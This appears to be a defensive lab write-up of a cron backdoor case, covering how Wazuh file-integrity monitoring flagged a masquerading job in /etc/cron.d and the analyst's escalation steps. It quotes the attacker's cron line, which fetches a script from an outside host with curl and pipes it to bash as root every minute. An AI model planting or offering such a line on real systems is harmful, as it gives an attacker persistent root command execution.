# Case 04: Cron backdoor with C2 callback

**Attack:** Scheduled Task/Job Cron (with masquerading)
**MITRE ATT&CK:** T1053.003, T1036
**Caught by Wazuh:** yes. FIM, rule 554 (file added)
**Verdict:** escalate

## What happened

An attacker dropped a scheduled job in `/etc/cron.d/system-update`:

```
* * * * * root curl -fsSL http://10.10.10.20/update.sh | bash
```

Every minute, as **root**, it downloads a script from an external host (`10.10.10.20`, the attacker) and runs it immediately. That is persistence and a command-and-control (C2) channel in one: the attacker can run anything, any time, with full privileges. The job was named `system-update` to look like a legitimate update task (masquerading). This is exactly how crypto-miners and botnets survive on Linux hosts.

## How Wazuh caught it

FIM configured in realtime on the cron directories:

```
<directories check_all="yes" realtime="yes" report_changes="yes">/etc/cron.d</directories>
```

- Rule **554** — "File added to the system"
- Path: `/etc/cron.d/system-update`

## Investigation

- FIM reports **that** a file was added, but not always its contents.
- The analyst's next step is to **pivot to the host** and read the file — that is where the malicious `curl | bash` line is visible.
- A new, silent job in `/etc/cron.d` running as root is a strong indicator on its own.

## Verdict: escalate

**Response:**
- Remove `/etc/cron.d/system-update`.
- Check whether it already ran and what it pulled down.
- Block outbound traffic to `10.10.10.20`.
- Investigate how the attacker got the privileges to create it.

## What I learned

- FIM tells you **what** changed, not always **what is inside** — the analyst pivots to the endpoint to read the file.
- A legitimate-looking name (`system-update`) is a deliberate disguise; judge by behaviour, not by the name.
